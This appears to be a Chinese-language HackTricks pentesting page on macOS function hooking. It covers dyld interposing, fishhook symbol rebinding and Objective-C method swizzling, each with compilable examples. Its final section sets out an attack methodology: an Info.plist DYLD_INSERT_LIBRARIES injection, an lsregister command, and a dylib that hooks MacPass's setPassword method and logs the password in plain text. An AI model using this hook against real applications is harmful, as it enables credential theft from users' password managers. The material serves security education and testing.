# <span class="translation-source-anchor" id="macos-function-hooking"></span>macOS 函数挂钩

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>函数插桩

创建一个带有 **dylib** 的库，其中包含一个 **`__interpose`（`__DATA___interpose`）** 区段（或标记为 **`S_INTERPOSING`** 的区段），其中包含指向以下对象的**函数指针**元组：**原始**函数和**替换**函数。

然后，使用 **`DYLD_INSERT_LIBRARIES`** **注入**该 dylib（插桩必须在主应用加载之前进行）。显然，[此处同样适用对 **`DYLD_INSERT_LIBRARIES`** 的使用所施加的**限制** ](macos-library-injection/index.html#check-restrictions)。

### <span class="translation-source-anchor" id="interpose-printf"></span>插桩 printf

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> 可使用 **`DYLD_PRINT_INTERPOSING`** 环境变量调试插桩；该变量会打印插桩过程。

另请注意，**插桩发生在进程与已加载库之间**，对共享库缓存不起作用。

### <span class="translation-source-anchor" id="dynamic-interposing"></span>动态插桩

现在也可以通过 **`dyld_dynamic_interpose`** 函数动态插桩。这样便可以**以编程方式**在**运行时**拦截函数，而不必只在**启动之初**进行。

只需指明**元组**，其中包含要替换的**函数及其替代**函数。

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>导入表重绑定（fishhook 风格）

如果你已经在**进程内部**执行代码，并且希望在不重新启动目标的情况下挂钩**导入的 C 函数**，一种非常常见的基本方法是**符号重绑定**（由 **`fishhook`** 推广）。

这种技术不使用 **`__interpose`** 段，而是遍历 Mach-O 元数据（`__LINKEDIT` -> 间接符号表 -> `__la_symbol_ptr` / `__nl_symbol_ptr`），并**覆盖当前映像使用的导入槽**。这对于挂钩**已在运行**的进程中的函数，或使用 **`rebind_symbols_image`** 仅挂钩**单个映像**非常有用。<sup>[[2]](#references)</sup>

> [!TIP]
> 这只会影响实际通过**导入指针**进行的调用。如果目标函数在同一映像中被**直接调用**，就没有可供重写的导入槽，因此这种技术无法捕获该调用点。

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

在近期版本的 macOS 中，许多重绑定目标已不再位于可写的 **`__DATA`** 页面中。重绑定器通常需要在修补指针之前，暂时将 **`__DATA_CONST`** 设置为可写。此外，在 Apple Silicon / **`arm64e`** 上，你应当预期 **`__AUTH_CONST.__auth_got`** 中存在经过身份验证的指针和额外的间接层，因此只扫描传统延迟/非延迟符号指针段的重绑定器可能会漏掉某些调用点。<sup>[[3]](#references)</sup>

> [!CAUTION]
> **`arm64e`** ABI 对许多函数指针使用**指针认证（PAC）**。在 Intel 上曾经有效的盲目指针写入，在 Apple Silicon 上可能会破坏调用点。编写自己的重绑定器或内联钩子时，请准备使用 **`<ptrauth.h>`** 辅助函数，例如 **`ptrauth_sign_unauthenticated`** 或 **`ptrauth_auth_and_resign`**，并针对 **`arm64e`** 目标进行专门测试。

有关 **`__AUTH`**、**`__AUTH_CONST`** 和 **`__auth_got`** 的更多详情， 请查看[此页面](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md)。

## <span class="translation-source-anchor" id="method-swizzling"></span>方法交换（Method Swizzling）

在 Objective-C 中，方法的调用方式如下：**`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

需要提供 **对象**、**方法** 和 **参数**。调用方法时，会使用函数 **`objc_msgSend`** **发送一条消息**：`int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

对象是 **`someObject`**，方法是 **`@selector(method1p1:p2:)`**，参数是 **value1** 和 **value2**。

沿着对象结构，可以找到一个**方法数组**，其中**存放着**方法的**名称**和指向方法代码的**指针**。<sup>[[1]](#references)</sup>

> [!CAUTION]
> 请注意，由于方法和类是根据名称访问的，这些信息会存储在二进制文件中，因此可以使用 `otool -ov </path/bin>` 或 [`class-dump </path/bin>`](https://github.com/nygard/class-dump) 获取。

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>访问原始方法

可以访问方法的信息，例如名称、参数数量或地址，如以下示例所示：

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>使用 method_exchangeImplementations 进行方法交换

函数 **`method_exchangeImplementations`** 可用于**更改** **地址**， **实现**，即**用一个函数替换另一个函数**。

> [!CAUTION]
> 因此，调用一个函数时，**实际执行的是另一个函数**。

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> 在这种情况下，如果**合法方法的实现代码**会验证**方法**的**名称**，就可能**检测**到这种交换， **检测**这种方法交换并阻止其运行。
>
> 以下技术没有这一限制。

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>使用 method_setImplementation 进行方法交换

前一种方式比较奇怪，因为它会将两个方法的实现相互交换。使用函数 **`method_setImplementation`**，可以**更改**一个**方法的实现**，将其替换为**另一个方法的实现**。

如果要在新实现中调用原方法，请务必在覆盖原实现之前，**保存原实现的地址**，否则之后会很难找到该地址。

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Hook 攻击方法论

本页讨论了多种 hook 函数的方法。不过，这些方法都需要**在目标进程内运行代码**。

要做到这一点，最简单的方法是通过环境变量注入 [Dyld 或劫持](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md)。不过，我想也可以通过 [Dylib 进程注入](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port)来实现。

不过，这两种方法都**仅适用于** **未受保护的**二进制文件/进程。查看各项技术以了解更多限制。

不过，函数钩子攻击有非常明确的目的：攻击者会借此**从进程内部窃取敏感信息**（否则直接进行进程注入攻击就行了）。这些敏感信息可能位于用户下载的应用中，例如 MacPass。

因此，攻击者会尝试寻找漏洞，或移除应用程序的签名，然后通过应用的 Info.plist 注入 **`DYLD_INSERT_LIBRARIES`** 环境变量，添加类似以下内容：

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

然后**重新注册**该应用：

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

在该库中加入用于窃取信息的钩子代码：密码、消息……

> [!CAUTION]
> 请注意，在较新版本的 macOS 中，如果你**移除了**应用程序二进制文件的签名，且该应用此前已运行过，macOS 将**不再执行该应用程序**。

#### <span class="translation-source-anchor" id="library-example"></span>库示例

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [方法交换（Method Swizzling）- NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook：简化 Mach-O 二进制文件中符号动态重绑定过程的库](https://github.com/facebook/fishhook)
- [3] [指针身份验证 — Clang 文档](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


